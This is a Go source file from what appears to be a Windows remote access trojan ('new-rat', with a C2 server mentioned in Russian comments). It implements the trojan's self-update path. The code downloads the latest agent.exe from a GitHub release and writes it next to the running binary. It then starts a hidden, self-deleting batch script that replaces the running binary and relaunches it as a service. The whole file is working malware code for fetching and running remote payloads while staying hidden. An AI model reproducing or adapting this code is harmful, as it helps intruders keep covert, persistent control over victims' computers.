//go:build windows

package agent

// Самообновление с GitHub Releases: без C2-сервера.
// Качаем ассет agent.exe последнего релиза и подменяем себя тем же .bat-скриптом,
// что и C2-путь (applyUpdate).

import (
	"bytes"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
)

// ghRepo — репозиторий релизов; переменная пакета, чтобы можно было переопределить.
var ghRepo = "P0leno/new-rat"

// ghToken — необязательный токен для закрытого репозитория (пусто — без авторизации).
// Задаётся -ldflags "-X .../agent.ghToken=..." или переменной окружения NEWRAT_GH_TOKEN.
var ghToken = ""

const (
	ghAgentName = "agent.exe"
	ghMaxBytes  = 64 << 20
)

var (
	ghClient   = &http.Client{Timeout: 30 * time.Second}
	ghDlClient = &http.Client{
		Timeout: 5 * time.Minute,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 10 {
				return errors.New("github: слишком много редиректов")
			}
			// ассет отдаётся с objects.githubusercontent.com: Go там снимает
			// Authorization, а без него закрытый репозиторий даст 404
			req.Header.Set("User-Agent", "new-rat-agent")
			if tok := ghAuth(); tok != "" {
				req.Header.Set("Authorization", "Bearer "+tok)
			}
			return nil
		},
	}
)

// ghAuth — токен: сначала ldflags-переменная, затем окружение.
func ghAuth() string {
	if ghToken != "" {
		return ghToken
	}
	return os.Getenv("NEWRAT_GH_TOKEN")
}

// ghGet — GET с общими заголовками api.github.com.
func ghGet(client *http.Client, url string) (*http.Response, error) {
	req, err := http.NewRequest(http.MethodGet, url, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("User-Agent", "new-rat-agent")
	req.Header.Set("Accept", "application/vnd.github+json")
	if tok := ghAuth(); tok != "" {
		req.Header.Set("Authorization", "Bearer "+tok)
	}
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	if resp.StatusCode != http.StatusOK {
		resp.Body.Close()
		switch resp.StatusCode {
		case http.StatusNotFound:
			return nil, errors.New("github: HTTP 404 (нет релиза, ассета или репозиторий закрыт без токена)")
		case http.StatusForbidden:
			return nil, errors.New("github: HTTP 403 (лимит запросов или неверный токен)")
		}
		return nil, fmt.Errorf("github: HTTP %d", resp.StatusCode)
	}
	return resp, nil
}

// ghLatest — тег и ссылка на ассет agent.exe последнего релиза.
func ghLatest(repo string) (string, string, error) {
	resp, err := ghGet(ghClient, "https://api.github.com/repos/"+repo+"/releases/latest")
	if err != nil {
		return "", "", err
	}
	defer resp.Body.Close()
	var rel struct {
		TagName string `json:"tag_name"`
		Assets  []struct {
			Name string `json:"name"`
			URL  string `json:"browser_download_url"`
		} `json:"assets"`
	}
	if err := json.NewDecoder(io.LimitReader(resp.Body, 1<<20)).Decode(&rel); err != nil {
		return "", "", fmt.Errorf("github: разбор ответа: %w", err)
	}
	for _, as := range rel.Assets {
		if as.Name == ghAgentName {
			return rel.TagName, as.URL, nil
		}
	}
	return "", "", fmt.Errorf("github: в релизе %q нет %s", rel.TagName, ghAgentName)
}

// ghDownload — тело ассета, не больше 64 МиБ.
func ghDownload(url string) ([]byte, error) {
	resp, err := ghGet(ghDlClient, url)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, ghMaxBytes+1))
	if err != nil {
		return nil, err
	}
	if len(raw) > ghMaxBytes {
		return nil, errors.New("github: ассет больше 64 МиБ")
	}
	return raw, nil
}

// applyUpdate — общая часть: запись <exe>.new, .bat-подмена и перезапуск через 3 с.
func applyUpdate(raw []byte) (string, error) {
	exe, err := selfPath()
	if err != nil {
		return "", err
	}
	newPath := exe + ".new"
	if err := os.WriteFile(newPath, raw, 0700); err != nil {
		return "", err
	}
	bat := filepath.Join(filepath.Dir(exe), "upd.bat")
	script := strings.Join([]string{
		"@echo off",
		"timeout /t 3 /nobreak >nul",
		fmt.Sprintf("move /y \"%s\" \"%s\"", newPath, exe),
		fmt.Sprintf("start \"\" \"%s\" -service", exe),
		"del \"%~f0\"",
	}, "\r\n")
	if err := os.WriteFile(bat, []byte(script), 0700); err != nil {
		return "", err
	}
	cmd := exec.Command("cmd", "/C", "start", "/min", "cmd", "/C", bat)
	cmd.SysProcAttr = hiddenAttr()
	if err := cmd.Start(); err != nil {
		return "", err
	}
	return "обновление запущено, перезапуск через 3 с", nil
}

// doGhUpdate — обновление с GitHub Releases; уже применённый тег повторно не качаем.
func (a *Agent) doGhUpdate() (string, error) {
	tag, url, err := ghLatest(ghRepo)
	if err != nil {
		return "", err
	}
	if st, err := loadState(); err == nil && st.GhTag == tag {
		return "уже обновлён до " + tag, nil
	}
	raw, err := ghDownload(url)
	if err != nil {
		return "", err
	}
	if len(raw) < 100_000 {
		return "", fmt.Errorf("короткий бинарь: %d", len(raw))
	}
	if !bytes.HasPrefix(raw, []byte("MZ")) {
		return "", errors.New("не exe: нет сигнатуры MZ")
	}
	msg, err := applyUpdate(raw)
	if err != nil {
		return "", err
	}
	st, lerr := loadState()
	if lerr != nil {
		st = State{}
	}
	st.GhTag = tag
	if err := saveState(st); err != nil {
		return msg, nil // тег — оптимизация, обновление уже запущено
	}
	return msg, nil
}
